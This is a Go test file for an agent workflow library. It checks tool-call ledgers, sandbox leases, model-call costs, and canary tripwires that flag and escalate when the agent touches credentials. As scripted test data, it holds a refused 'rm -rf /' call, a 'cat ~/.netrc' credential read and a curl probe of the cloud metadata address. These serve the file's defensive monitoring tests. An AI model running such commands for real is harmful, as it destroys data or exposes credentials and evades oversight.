package operant

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"maps"
	"path"
	"slices"
	"strings"
	"sync"
	"testing"
	"testing/fstest"
	"time"

	"github.com/stretchr/testify/mock"
	commonpb "go.temporal.io/api/common/v1"
	"go.temporal.io/sdk/activity"
	"go.temporal.io/sdk/client"
	"go.temporal.io/sdk/converter"
	"go.temporal.io/sdk/interceptor"
	"go.temporal.io/sdk/temporal"
	"go.temporal.io/sdk/testsuite"
	"go.temporal.io/sdk/worker"
	"go.temporal.io/sdk/workflow"
	"google.golang.org/protobuf/encoding/protojson"
	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/anypb"
	"google.golang.org/protobuf/types/known/durationpb"
	"google.golang.org/protobuf/types/known/emptypb"
	"google.golang.org/protobuf/types/known/structpb"
	"google.golang.org/protobuf/types/known/timestamppb"

	agentv1 "github.com/metacensus/library-agents/gen/agent/v1"
	execdv1 "github.com/metacensus/library-agents/gen/execd/v1"
	operantv1 "github.com/metacensus/library-agents/gen/operant/v1"
	sandboxv1 "github.com/metacensus/library-agents/gen/sandbox/v1"
	agent "github.com/metacensus/library-agents/lib/agent/v1"
	"github.com/metacensus/library-agents/lib/codec/v1"
	"github.com/metacensus/library-agents/lib/data"
	"github.com/metacensus/library-agents/lib/grant"
	"github.com/metacensus/library-agents/lib/sandbox/v1/handle"
	transcript "github.com/metacensus/library-agents/lib/transcript/v1"
	agentmocks "github.com/metacensus/library-agents/mocks/agent/v1"
	sandboxmocks "github.com/metacensus/library-agents/mocks/sandbox/v1"
)

// testOperant is the tests' definition: a Task in, Instructions out.
type (
	testOperant = Operant[*agentv1.Task, *agentv1.Instructions]
	testStage   = Stage[*agentv1.Task, *agentv1.Instructions]
	testGate    = Gate[*agentv1.Task, *agentv1.Instructions]
	testRound   = Round[*agentv1.Task, *agentv1.Instructions]
)

const (
	workflowID  = "Test-1"
	charterJSON = `{"scope": "fix #7"}`
	// outputWait is handle.Run's wait on each Output call, in seconds.
	outputWait = 600
)

// transcripts holds every test's transcripts. A page is keyed by its hash, so
// tests that share a workflow id never read each other's.
var transcripts = transcript.New(transcript.NewMemory())

// registerModel registers agents as the operant worker does, over
// transcripts, so agents reads each call's whole context.
func registerModel(env *testsuite.TestWorkflowEnvironment, agents agentv1.AgentsActivities) {
	agentv1.RegisterAgentsActivities(env, agent.Transcribed(agents, transcripts))
}

// conversation is the whole of an Agent's state's conversation: what its
// transcript holds, then its context.
func conversation(s *agentv1.State) *agentv1.Context {
	held, err := transcripts.Read(context.Background(), s.GetTranscript())
	if err != nil {
		panic(err)
	}
	return &agentv1.Context{Messages: append(held, s.GetContext().GetMessages()...)}
}

func definition() testOperant {
	skill := fstest.MapFS{"SKILL.md": {Data: []byte("---\nname: review\ndescription: Reviews a diff.\n---\nRead the diff first.\n")}}
	return testOperant{
		Name: "Test",
		Agent: agent.Def{
			Provider: "test",
			Model:    "claude-test",
			Sandbox:  "container",
			Tools:    []agent.Toolset{agent.Command},
			Skills:   []agent.Skill{agent.NewSkill(skill)},
			Prompt:   agent.Prompt{Fixed: "You are an author.", Charter: "Task: {{.Scope}}"},
		},
		Conclude: []testStage{{Gates: []testGate{
			Command[*agentv1.Task, *agentv1.Instructions]("test", "make test"),
			Command[*agentv1.Task, *agentv1.Instructions]("lint", "make lint"),
		}}},
	}
}

// naming makes the definition name job and pin no model.
func naming(job string) func(*testOperant) {
	return func(op *testOperant) { op.Agent.Provider, op.Agent.Model, op.Agent.Job.Type = "", "", job }
}

// gated adds a stage of gates after the definition's.
func gated(gates ...testGate) func(*testOperant) {
	return func(op *testOperant) {
		op.Conclude = append(op.Conclude, testStage{Gates: gates})
	}
}

// canaried sets the definition's canaries.
func canaried(canaries ...*operantv1.Canary) func(*testOperant) {
	return func(op *testOperant) {
		op.Canaries = canaries
	}
}

// netrc is a consequential canary, metadata a silent one.
var (
	netrc    = &operantv1.Canary{Name: "netrc", Tag: operantv1.Tag_TAG_CONSEQUENTIAL, Marks: []string{"/home/agent/.netrc", "canary-7f3a9c"}}
	metadata = &operantv1.Canary{Name: "metadata", Tag: operantv1.Tag_TAG_SILENT, Marks: []string{"169.254.169.254"}}
)

func charter(json string) converter.RawValue {
	return converter.NewRawValue(&commonpb.Payload{
		Metadata: map[string][]byte{converter.MetadataEncoding: []byte(converter.MetadataEncodingProtoJSON)},
		Data:     []byte(json),
	})
}

func reply(content string, calls ...*agentv1.ToolCall) *agentv1.CallModelOutput {
	return &agentv1.CallModelOutput{Reply: &agentv1.Message{Role: "assistant", Content: content, ToolCalls: calls}}
}

// withCall is out holding what served the call and its usage.
func withCall(out *agentv1.CallModelOutput, served *agentv1.Served, usage *agentv1.Usage) *agentv1.CallModelOutput {
	out.Served, out.Usage = served, usage
	return out
}

func call(id, name, input string) *agentv1.ToolCall {
	return &agentv1.ToolCall{Id: id, Name: name, Input: input}
}

func finish(text string) *agentv1.ToolCall {
	return call("f-"+text, "finish", `{"output": {"text": "`+text+`"}, "artifacts": ["/work/notes.md"]}`)
}

// wrapped is m in an Any, which a literal message always marshals to.
func wrapped(m proto.Message) *anypb.Any {
	out, err := anypb.New(m)
	if err != nil {
		panic(err)
	}
	return out
}

// finished is the Result of finish(text) once the gates pass.
func finished(text string) *operantv1.Result {
	return &operantv1.Result{Output: wrapped(&agentv1.Instructions{Text: text}), Artifacts: []string{"/work/notes.md"}}
}

// said flattens a context into what the model reads.
func said(c *agentv1.Context) string {
	var all []string
	for _, m := range c.GetMessages() {
		all = append(all, m.GetContent())
		for _, out := range m.GetToolOutputs() {
			all = append(all, out.GetOutput())
		}
	}
	return strings.Join(all, "\n")
}

// signalsSent waits out the mocks of the signals a workflow sends, which the
// test env runs on goroutines it never joins, counts the toolsets markers and
// SideEffects it records, and logs each signal and cancel it sends, and each child it starts.
type signalsSent struct {
	interceptor.WorkerInterceptorBase
	sync.WaitGroup
	toolsetsMarkers int
	log             []string
	children        []started
	// told is each Message sent, by the ID it went to.
	told map[string][]*operantv1.MessageInput
	// granted is the tokens of each BudgetGrant sent, by the ID it went to.
	granted map[string][]uint64

	// sideEffects counts the SideEffects the workflow records, and brief is the first's value as recorded, where it is JSON.
	sideEffects int
	brief       json.RawMessage
	// commands is each command the workflow asks for, in order: an activity, a
	// timer (Sleep and the idle clock's included), a SideEffect, a child, a
	// search attribute or memo upsert, or a Nexus operation. A version marker
	// is no command; versions holds what each GetVersion answered.
	commands []string
	versions map[string]workflow.Version
}

// started is a child workflow as its parent started it.
type started struct {
	options workflow.ChildWorkflowOptions
	args    []any
}

func (s *signalsSent) on(env *testsuite.TestWorkflowEnvironment, target, name string, fn func(arg any) error) *testsuite.MockCallWrapper {
	return env.OnSignalExternalWorkflow(mock.Anything, target, "", name, mock.Anything).
		Return(func(_, _, _, _ string, arg any) error { defer s.Done(); return fn(arg) })
}

func (s *signalsSent) InterceptWorkflow(_ workflow.Context, next interceptor.WorkflowInboundInterceptor) interceptor.WorkflowInboundInterceptor {
	return &signalsSentInbound{interceptor.WorkflowInboundInterceptorBase{Next: next}, s}
}

type signalsSentInbound struct {
	interceptor.WorkflowInboundInterceptorBase
	sent *signalsSent
}

func (i *signalsSentInbound) Init(outbound interceptor.WorkflowOutboundInterceptor) error {
	return i.Next.Init(&signalsSentOutbound{interceptor.WorkflowOutboundInterceptorBase{Next: outbound}, i.sent})
}

type signalsSentOutbound struct {
	interceptor.WorkflowOutboundInterceptorBase
	sent *signalsSent
}

func (o *signalsSentOutbound) SignalExternalWorkflow(ctx workflow.Context, workflowID, runID, signalName string, arg any) workflow.Future {
	// A child's own env takes the signal, with no mock to wait on.
	if !slices.ContainsFunc(o.sent.children, func(c started) bool { return c.options.WorkflowID == workflowID }) {
		o.sent.Add(1)
	}
	if in, ok := arg.(*operantv1.MessageInput); ok && signalName == MessageSignalName {
		if o.sent.told == nil {
			o.sent.told = map[string][]*operantv1.MessageInput{}
		}
		o.sent.told[workflowID] = append(o.sent.told[workflowID], in)
	}
	if g, ok := arg.(*operantv1.BudgetGrant); ok && signalName == BudgetGrantSignalName {
		if o.sent.granted == nil {
			o.sent.granted = map[string][]uint64{}
		}
		o.sent.granted[workflowID] = append(o.sent.granted[workflowID], g.GetTokens())
	}
	o.sent.log = append(o.sent.log, signalName+" to "+workflowID)
	return o.Next.SignalExternalWorkflow(ctx, workflowID, runID, signalName, arg)
}

func (o *signalsSentOutbound) RequestCancelExternalWorkflow(ctx workflow.Context, workflowID, runID string) workflow.Future {
	o.sent.log = append(o.sent.log, "cancel "+workflowID)
	return o.Next.RequestCancelExternalWorkflow(ctx, workflowID, runID)
}

func (o *signalsSentOutbound) ExecuteChildWorkflow(ctx workflow.Context, childWorkflowType string, args ...any) workflow.ChildWorkflowFuture {
	child := started{workflow.GetChildWorkflowOptions(ctx), args}
	o.record("child " + childWorkflowType + " " + child.options.WorkflowID)
	future := o.Next.ExecuteChildWorkflow(ctx, childWorkflowType, args...)
	// A child counts before the Get of its start returns, so a parent that signals it next finds it counted.
	return &recordedStart{future, func() { o.sent.children = append(o.sent.children, child) }, false}
}

// recordedStart records its child when the Get of its start, or of its result, first succeeds.
type recordedStart struct {
	workflow.ChildWorkflowFuture
	record func()
	done   bool
}

func (f *recordedStart) Get(ctx workflow.Context, valuePtr any) error {
	err := f.ChildWorkflowFuture.Get(ctx, valuePtr)
	if err == nil {
		f.recorded()
	}
	return err
}

func (f *recordedStart) recorded() {
	if !f.done {
		f.done = true
		f.record()
	}
}

func (f *recordedStart) GetChildWorkflowExecution() workflow.Future {
	return &recordedExecution{f.ChildWorkflowFuture.GetChildWorkflowExecution(), f}
}

type recordedExecution struct {
	workflow.Future
	start *recordedStart
}

func (e *recordedExecution) Get(ctx workflow.Context, valuePtr any) error {
	err := e.Future.Get(ctx, valuePtr)
	if err == nil {
		e.start.recorded()
	}
	return err
}

func (o *signalsSentOutbound) record(command string) {
	o.sent.commands = append(o.sent.commands, command)
}

func (o *signalsSentOutbound) ExecuteActivity(ctx workflow.Context, activityType string, args ...any) workflow.Future {
	o.record("activity " + activityType)
	return o.Next.ExecuteActivity(ctx, activityType, args...)
}

func (o *signalsSentOutbound) ExecuteLocalActivity(ctx workflow.Context, activityType string, args ...any) workflow.Future {
	o.record("local activity " + activityType)
	return o.Next.ExecuteLocalActivity(ctx, activityType, args...)
}

// NewTimer and NewTimerWithOptions are separate entries in the SDK: Sleep and
// the idle clock's timers arrive at NewTimerWithOptions.
func (o *signalsSentOutbound) NewTimer(ctx workflow.Context, d time.Duration) workflow.Future {
	o.record("timer " + d.String())
	return o.Next.NewTimer(ctx, d)
}

func (o *signalsSentOutbound) NewTimerWithOptions(ctx workflow.Context, d time.Duration, options workflow.TimerOptions) workflow.Future {
	o.record("timer " + d.String())
	return o.Next.NewTimerWithOptions(ctx, d, options)
}

func (o *signalsSentOutbound) UpsertSearchAttributes(ctx workflow.Context, attributes map[string]any) error {
	o.record("upsert search attributes")
	return o.Next.UpsertSearchAttributes(ctx, attributes)
}

func (o *signalsSentOutbound) UpsertTypedSearchAttributes(ctx workflow.Context, attributes ...temporal.SearchAttributeUpdate) error {
	o.record("upsert search attributes")
	return o.Next.UpsertTypedSearchAttributes(ctx, attributes...)
}

func (o *signalsSentOutbound) UpsertMemo(ctx workflow.Context, memo map[string]any) error {
	o.record("upsert memo")
	return o.Next.UpsertMemo(ctx, memo)
}

func (o *signalsSentOutbound) ExecuteNexusOperation(ctx workflow.Context, input interceptor.ExecuteNexusOperationInput) workflow.NexusOperationFuture {
	o.record(fmt.Sprintf("nexus operation %v", input.Operation))
	return o.Next.ExecuteNexusOperation(ctx, input)
}

func (o *signalsSentOutbound) GetVersion(ctx workflow.Context, changeID string, minSupported, maxSupported workflow.Version) workflow.Version {
	v := o.Next.GetVersion(ctx, changeID, minSupported, maxSupported)
	if o.sent.versions == nil {
		o.sent.versions = map[string]workflow.Version{}
	}
	o.sent.versions[changeID] = v
	return v
}

func (o *signalsSentOutbound) SideEffect(ctx workflow.Context, f func(workflow.Context) any) converter.EncodedValue {
	o.record("side effect")
	o.sent.sideEffects++
	value := o.Next.SideEffect(ctx, f)
	// A resumed run's first is no brief, and a proto value does not decode as JSON.
	if o.sent.sideEffects == 1 && value.Get(&o.sent.brief) != nil {
		o.sent.brief = nil
	}
	return value
}

func (o *signalsSentOutbound) MutableSideEffect(ctx workflow.Context, id string, f func(workflow.Context) any, equals func(a, b any) bool) converter.EncodedValue {
	o.record("mutable side effect " + id)
	same := false
	value := o.Next.MutableSideEffect(ctx, id, f, func(a, b any) bool { same = equals(a, b); return same })
	if id == toolsetsChange && !same {
		o.sent.toolsetsMarkers++
	}
	return value
}

func TestOperant_Workflow(t *testing.T) {
	start := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	bound := make([]*agentv1.CallModelOutput, turnsPerRun)
	for i := range bound {
		bound[i] = reply("thinking")
	}
	refuseFirst := func(workflow.Context, *agentv1.Task, *Result[*agentv1.Instructions], *sandboxv1.Handle) error {
		steps = append(steps, "after")
		if len(steps) == 1 {
			return temporal.NewNonRetryableApplicationError("notes.md is empty", "Refused", nil)
		}
		return nil
	}
	afterQuit := func(op *testOperant) {
		op.OneShot = true
		op.After = func(ctx workflow.Context, _ *agentv1.Task, result *Result[*agentv1.Instructions], sandbox *sandboxv1.Handle) error {
			steps = append(steps, fmt.Sprintf("after %q on %s at %v", result.Quit, sandbox.GetSandboxId(), workflow.Now(ctx).Sub(start)))
			return nil
		}
	}
	closesOnBuild := func(times int) func(*testsuite.TestWorkflowEnvironment, *sandboxmocks.MockCommandsActivities) {
		return func(env *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
			commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "make build"}})).
				Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
					env.SignalWorkflow(sandboxv1.SandboxLeaseDenySignalName, &sandboxv1.SandboxLeaseDenyInput{
						SandboxId: strings.TrimPrefix(activity.GetInfo(ctx).TaskQueue, "sandbox-"), Cause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED, Reason: "sandbox closed",
					})
				}).
				Return(&sandboxv1.RunResult{Process: "p1"}, nil).Times(times)
		}
	}
	// pagedGate fails make test once over two pages, 43293 bytes of output:
	// Run's elided 5000 of its own, and Output's ends it.
	runPage := strings.Repeat("a", 8<<10) + "\n[5000 bytes elided]\n" + strings.Repeat("b", 100) + "\n" + `[running for 30s; next: output(process: "p1")]`
	outputPage := strings.Repeat("c", 30000) + "\n[exited 1 after 1m]"
	pagedGate := func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
		commands.EXPECT().Run(mock.Anything, mock.MatchedBy(func(in *sandboxv1.RunInput) bool { return in.GetArgs().GetCommand() == "make test" })).
			Return(&sandboxv1.RunResult{Process: "p1", Cursor: 13292, Output: runPage, State: &execdv1.State{Status: execdv1.Status_STATUS_RUNNING}}, nil).Once()
		commands.EXPECT().Output(mock.Anything, mock.Anything).
			Return(&sandboxv1.OutputResult{Output: outputPage, Cursor: 43293, State: &execdv1.State{Status: execdv1.Status_STATUS_EXITED, Exit: 1}}, nil).Once()
	}
	left := session(&agentv1.WorkingDirectory{Path: "/workspace/src"}, &agentv1.Cursors{Cursors: map[string]int64{"p1": 3}})
	// resumed is a run continued as new, its renewal due, offering tools.
	resumed := func(tools ...agent.Toolset) *operantv1.Resume {
		return &operantv1.Resume{
			Agent: &agentv1.State{Provider: "test", Model: "claude-test", Tools: agent.Def{Tools: tools}.Offered(), Session: left,
				Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
			Entries: []*operantv1.Entry{message("resumed")},
			Lease:   &sandboxv1.Lease{SandboxId: "sb-1", TaskQueue: "sandbox-sb-1", Expiry: timestamppb.New(start.Add(time.Minute)), RenewBefore: durationpb.New(5 * time.Minute)},
		}
	}
	// working is a run continued as new mid-work, its lease lost in its last turn.
	working := func(oneShot bool) *operantv1.Resume {
		return &operantv1.Resume{
			Agent: &agentv1.State{Provider: "test", Model: "claude-test", Tools: definition().Agent.Offered(),
				Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
			Phase:   operantv1.Phase_PHASE_WORKING,
			OneShot: oneShot,
		}
	}
	oneShot := func(op *testOperant) { op.After, op.OneShot = refuseFirst, true }
	concludes := make([]*agentv1.CallModelOutput, concludedPerRun)
	for i := range concludes {
		concludes[i] = reply("", finish("again"))
	}
	type testCase struct {
		name    string
		edit    func(*testOperant)
		charter string // charterJSON when empty
		resume  *operantv1.Resume
		// oldVersion runs as a run past its first lease before release-on-finish.
		oldVersion  bool
		beforeRelet bool
		beforeLoss  bool
		beforeBound bool
		// beforeOneShot runs as a run started before one-shot-completes.
		beforeOneShot bool
		// beforeToolsets runs as a run started before toolsets.
		beforeToolsets bool
		// warm runs as a run started with warm-relet.
		warm bool
		// beforePrepared runs as a run started before warm-needs-prepare.
		beforePrepared bool
		// beforePrepareWarm runs as a run started before warm-prepare.
		beforePrepareWarm bool
		// beforeLedger runs as a run started before ledger-v1.
		beforeLedger bool
		// beforeModelCalls runs as a run started before model-calls-v1.
		beforeModelCalls bool
		// beforeGrant runs as a run started before grant-v1.
		beforeGrant bool
		// beforeDeliver runs as a run started before deliver-v1.
		beforeDeliver bool
		// fetchFailsAt is the Fetch, counted from 1, that fails, each attempt
		// with fetchErr, or a refusal naming no mark where it is unset, and
		// fetchClosesAt the one whose sandbox closes while it runs.
		fetchFailsAt, fetchClosesAt int
		fetchErr                    error
		// stepRequests adds each sandbox request, and each lease request, to steps.
		stepRequests bool
		// wantAdmits counts the runs of admitActivity.
		wantAdmits int
		// wantToolsRead, when set, is the Access the provider's Tools last read.
		wantToolsRead []grant.Access
		// wantOffered, when set, is every tool the first model call offers, by name.
		wantOffered []string
		// goneAt is the lease request, counted from 1, whose signal fails because its Sandbox workflow has closed.
		goneAt int
		// extraReleases counts the releases of a sandbox beyond its first.
		extraReleases int
		// notSaid is what no model call reads.
		notSaid  string
		leaseFor time.Duration                    // each grant's term; 25h, past a day asleep, when unset
		assign   string                           // the orchestrator's answer: "none", or the sandbox
		deny     *sandboxv1.SandboxLeaseDenyInput // the orchestrator's answer instead
		// requestDeniedAt is the request, counted from 1, the orchestrator denies for requestDeniedCause.
		requestDeniedAt    int
		requestDeniedCause sandboxv1.DenyCause
		// assignAfter delays the orchestrator's answer to a request, counted from 1.
		assignAfter map[int]time.Duration
		// unansweredAt is the lease request, counted from 1, that gets no answer.
		unansweredAt int
		// deniedAt is the lease request, counted from 1, its sandbox denies, for deniedCause or Leased.
		deniedAt    int
		deniedCause sandboxv1.DenyCause
		// deniedFrom is the lease request, counted from 1, from which its sandbox denies every one.
		deniedFrom int
		// staleDenyAt is the lease request, counted from 1, answered first by a deny naming sb-1.
		staleDenyAt int
		replies     []*agentv1.CallModelOutput
		toolsMock   func(*testsuite.TestWorkflowEnvironment, *sandboxmocks.MockCommandsActivities)
		gateExits   map[string][]int32 // each run's exit, by gate command
		during      map[int]string     // a message sent while the i-th model call runs
		after       time.Duration      // a message sent once asleep
		again       time.Duration      // a second message, "again", sent once asleep
		cancelAfter time.Duration
		// closedAt sends closed's deny as SandboxClosed.
		closedAt   time.Duration
		closed     string
		grantAfter map[int]time.Duration // delays the answer to a lease request, counted from 1
		// wantSaid holds what the i-th model call reads.
		wantSaid map[int][]string
		// wantFeedback is the whole of what the second model call reads last.
		wantFeedback string
		// wantInput is every user message the last model call reads, whole.
		wantInput  []string
		wantResult *operantv1.Result
		// wantLeaseRequests, when set, counts the first request and each renewal.
		wantLeaseRequests int
		// wantRelets counts the sandboxes leased after a release.
		wantRelets int
		// wantSideEffects, when set, counts the SideEffects recorded: a new
		// run's brief, offering and canaries, one per guarded call that
		// decoded, and, where the run holds canaries, one per call answered.
		wantSideEffects *int
		// wantToolsets, when set, is what each request names, its names
		// recorded where they differ from the last request's.
		wantToolsets [][]string
		// wantKept is a run continued as new with its lease held.
		wantKept bool
		// wantLost counts the sandboxes leased then closed, never released.
		wantLost int
		// wantWakes is each wake's logged outcome, in order.
		wantWakes []string
		// wantTimed is whether each wake's line carries sinceRelease.
		wantTimed    []bool
		wantSteps    []string
		wantResume   func(*testing.T, *operantv1.Resume)
		wantErrType  string
		wantDenied   LeaseDenied
		wantCancel   bool
		wantComplete bool
		// wantLedger, when set, is what GetLedger answers at the end.
		wantLedger *operantv1.Ledger
		// wantModelCalls, when set, is the Ledger's model calls at the end; a run before model-calls-v1 wants none.
		wantModelCalls []*operantv1.ModelCall
		// wantGrant, when set, is what GetGrant answers at the end.
		wantGrant *operantv1.Grant
		// unheard is what no model call's input holds, marshalled whole.
		unheard []string
		// wantWarned, when set, is what one Warn line holds, each.
		wantWarned []string
		// wantErrText, when set, is the error's message whole, and
		// wantErrCause what its cause holds, each after the wire.
		wantErrText, wantErrCause string
		// wantBrief, when set, is the brief's SideEffect as recorded.
		wantBrief string
		// wantPhases, when set, is each phase the gauge reports 1 for, in order.
		wantPhases []string
	}
	// long is a command past headBytes, a two-byte character straddling the cut.
	long := "echo " + strings.Repeat("é", 600)
	skillOut, err := definition().Agent.LoadSkill(`{"name": "review"}`)
	if err != nil {
		t.Fatal(err)
	}
	undecodable := refusedDecode(t, `{"nope": 1}`)
	refusal := func(id, tool string, args proto.Message, text string) *operantv1.LedgerEntry {
		e := &operantv1.LedgerEntry{CallId: id, Tool: tool, Refusal: text, Error: true, OutputBytes: uint32(len(text))}
		if args != nil {
			e.Args = wrapped(args)
		}
		return e
	}
	// detected is e, each canary a Detection in it.
	detected := func(e *operantv1.LedgerEntry, canaries ...*operantv1.Canary) *operantv1.LedgerEntry {
		for _, c := range canaries {
			e.Detections = append(e.Detections, &operantv1.Detection{Canary: c.GetName(), Tag: c.GetTag()})
		}
		return e
	}
	tests := []testCase{
		{
			name:       "success - the ledger holds each call answered but the stop's: a guard's refusal, an unknown tool, input that does not decode, a skill, a cut command and a call after the stop",
			wantPhases: []string{"asleep", "working", "asleep"},
			edit:       func(op *testOperant) { op.Agent.Policy = guarded("rm -rf /").Agent.Policy },
			replies: []*agentv1.CallModelOutput{
				reply("",
					call("c1", "run", `{"command": "rm -rf /"}`),
					call("c2", "fetch", `{}`),
					call("c3", "run", `{"nope": 1}`),
					call("c4", "skill", `{"name": "review"}`),
					call("c5", "run", `{"command": "`+long+`"}`),
				),
				reply("", call("q", "quit", `{"reason": "done"}`), call("c6", "run", `{"command": "ls"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: long}})).
					Return(&sandboxv1.RunResult{Process: "p1", Output: "éé"}, nil).Once()
			},
			wantResult: &operantv1.Result{Quit: "done"},
			wantLedger: &operantv1.Ledger{Entries: []*operantv1.LedgerEntry{
				refusal("c1", "run", &sandboxv1.RunArgs{Command: "rm -rf /"}, "run refused: not rm -rf /"),
				refusal("c2", "fetch", nil, `unknown tool "fetch"`),
				refusal("c3", "run", nil, undecodable),
				{CallId: "c4", Tool: "skill", Args: wrapped(must(structpb.NewStruct(map[string]any{"name": "review"}))), OutputBytes: uint32(len(skillOut))},
				{CallId: "c5", Tool: "run", Args: wrapped(&sandboxv1.RunArgs{Command: "echo " + strings.Repeat("é", 509)}), OutputBytes: 4},
				refusal("c6", "run", &sandboxv1.RunArgs{Command: "ls"}, "not run: a stop came first"),
			}},
		},
		{
			name:         "success - a run started before ledger-v1 keeps no ledger",
			beforeLedger: true,
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "fetch", `{}`)),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			wantResult: &operantv1.Result{Quit: "done"},
			wantLedger: &operantv1.Ledger{},
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				if _, ok := r.GetAgent().GetSession()[LedgerKey]; ok {
					t.Error("a run before ledger-v1 left a ledger in its Session")
				}
			},
		},
		{
			name: "success - the ledger holds one model call per call that answered, in order, its cost from the route's price, and none for a call that failed",
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.ModelChoice = &agentv1.ModelChoice{Job: "work", Flex: agentv1.Flex_FLEX_PINNED, Order: []*agentv1.Route{
					{Provider: "test", Model: "claude-small", Price: &agentv1.Price{Input: 4, CacheWrite: 5, CacheRead: 0.2, Output: 20}},
				}}
				return r
			}(),
			replies: []*agentv1.CallModelOutput{
				withCall(reply("", call("c1", "fetch", `{}`)), &agentv1.Served{Model: "claude-opus-5-5-20261101"},
					&agentv1.Usage{InputTokens: 2000, CacheReadInputTokens: 146000, OutputTokens: 2000}),
				withCall(reply("", call("q", "quit", `{"reason": "done"}`)), &agentv1.Served{Model: "claude-opus-5-5-20261101", Endpoint: "e"},
					&agentv1.Usage{InputTokens: 1, CacheCreationInputTokens: 2, CacheReadInputTokens: 5, OutputTokens: 1}),
			},
			wantResult:        &operantv1.Result{Quit: "done"},
			wantLeaseRequests: 1,
			wantModelCalls: []*operantv1.ModelCall{
				{
					Served: &agentv1.Served{Model: "claude-opus-5-5-20261101"}, MicroUsd: 77200, Took: durationpb.New(0),
					Usage: &agentv1.Usage{InputTokens: 2000, CacheReadInputTokens: 146000, OutputTokens: 2000},
				},
				{
					Served: &agentv1.Served{Model: "claude-opus-5-5-20261101", Endpoint: "e"}, MicroUsd: 35, Took: durationpb.New(0),
					Usage: &agentv1.Usage{InputTokens: 1, CacheCreationInputTokens: 2, CacheReadInputTokens: 5, OutputTokens: 1},
				},
			},
		},
		{
			name: "success - a route with no price, and a run with no choice, record a cost of zero",
			replies: []*agentv1.CallModelOutput{
				withCall(reply("", call("q", "quit", `{"reason": "done"}`)), nil, &agentv1.Usage{InputTokens: 9}),
			},
			wantResult:     &operantv1.Result{Quit: "done"},
			wantModelCalls: []*operantv1.ModelCall{{Usage: &agentv1.Usage{InputTokens: 9}, Took: durationpb.New(0)}},
		},
		{
			name:             "success - a run started before model-calls-v1 records none",
			beforeModelCalls: true,
			replies: []*agentv1.CallModelOutput{
				withCall(reply("", call("q", "quit", `{"reason": "done"}`)), nil, &agentv1.Usage{InputTokens: 9}),
			},
			wantResult: &operantv1.Result{Quit: "done"},
		},
		{
			name: "success - a resumed run appends to the ledger its last run left",
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.Session = maps.Clone(left)
				r.Agent.Session[LedgerKey] = wrapped(&operantv1.Ledger{Entries: []*operantv1.LedgerEntry{refusal("c0", "fetch", nil, `unknown tool "fetch"`)}})
				return r
			}(),
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "fetch", `{}`)),
				reply("", call("q", "quit", `{"reason": "done"}`)),
			},
			wantResult:        &operantv1.Result{Quit: "done"},
			wantLeaseRequests: 1,
			wantLedger: &operantv1.Ledger{Entries: []*operantv1.LedgerEntry{
				refusal("c0", "fetch", nil, `unknown tool "fetch"`),
				refusal("c1", "fetch", nil, `unknown tool "fetch"`),
			}},
		},
		{
			name: "success - a first run records its canaries; a silent touch is recorded only, a consequential one in the output alone opens the escalation, its call answered as it ran, and a turn with no tool call then waits",
			edit: canaried(netrc, metadata),
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cat ~/.netrc"}`), call("c2", "run", `{"command": "curl -s http://169.254.169.254/"}`)),
				reply("waiting"),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cat ~/.netrc"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Output: "password canary-7f3a9c"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "curl -s http://169.254.169.254/"}})).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "timed out"}, nil).Once()
			},
			wantSaid:        map[int][]string{1: {"password canary-7f3a9c", "timed out"}},
			notSaid:         "Detection",
			wantSideEffects: new(5),
			wantKept:        true,
			wantLedger: &operantv1.Ledger{Canaries: []*operantv1.Canary{netrc, metadata}, Entries: []*operantv1.LedgerEntry{
				{CallId: "c1", Tool: "run", Args: wrapped(&sandboxv1.RunArgs{Command: "cat ~/.netrc"}), OutputBytes: 22, Detections: []*operantv1.Detection{{Canary: "netrc", Tag: operantv1.Tag_TAG_CONSEQUENTIAL}}},
				{CallId: "c2", Tool: "run", Args: wrapped(&sandboxv1.RunArgs{Command: "curl -s http://169.254.169.254/"}), OutputBytes: 9, Detections: []*operantv1.Detection{{Canary: "metadata", Tag: operantv1.Tag_TAG_SILENT}}},
			}},
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				want := &operantv1.Entry{Kind: operantv1.Kind_KIND_ESCALATION, From: workflowID, Text: "Detection: canary netrc (consequential), touched by run call c1."}
				if !proto.Equal(r.GetEscalation(), want) || !r.GetWaiting() || len(r.GetEntries()) != 0 {
					t.Errorf("resume carries escalation %v, waiting %v and entries %v; want %v open, waiting, nothing unread", r.GetEscalation(), r.GetWaiting(), r.GetEntries(), want)
				}
			},
		},
		{
			name: "success - a resumed run detects by the canaries its first run recorded, never a later build's, and a consequential touch replaces the escalation open",
			edit: canaried(metadata),
			resume: func() *operantv1.Resume {
				r := resumed(agent.Command)
				r.Agent.Session = maps.Clone(left)
				r.Agent.Session[LedgerKey] = wrapped(&operantv1.Ledger{Canaries: []*operantv1.Canary{netrc}})
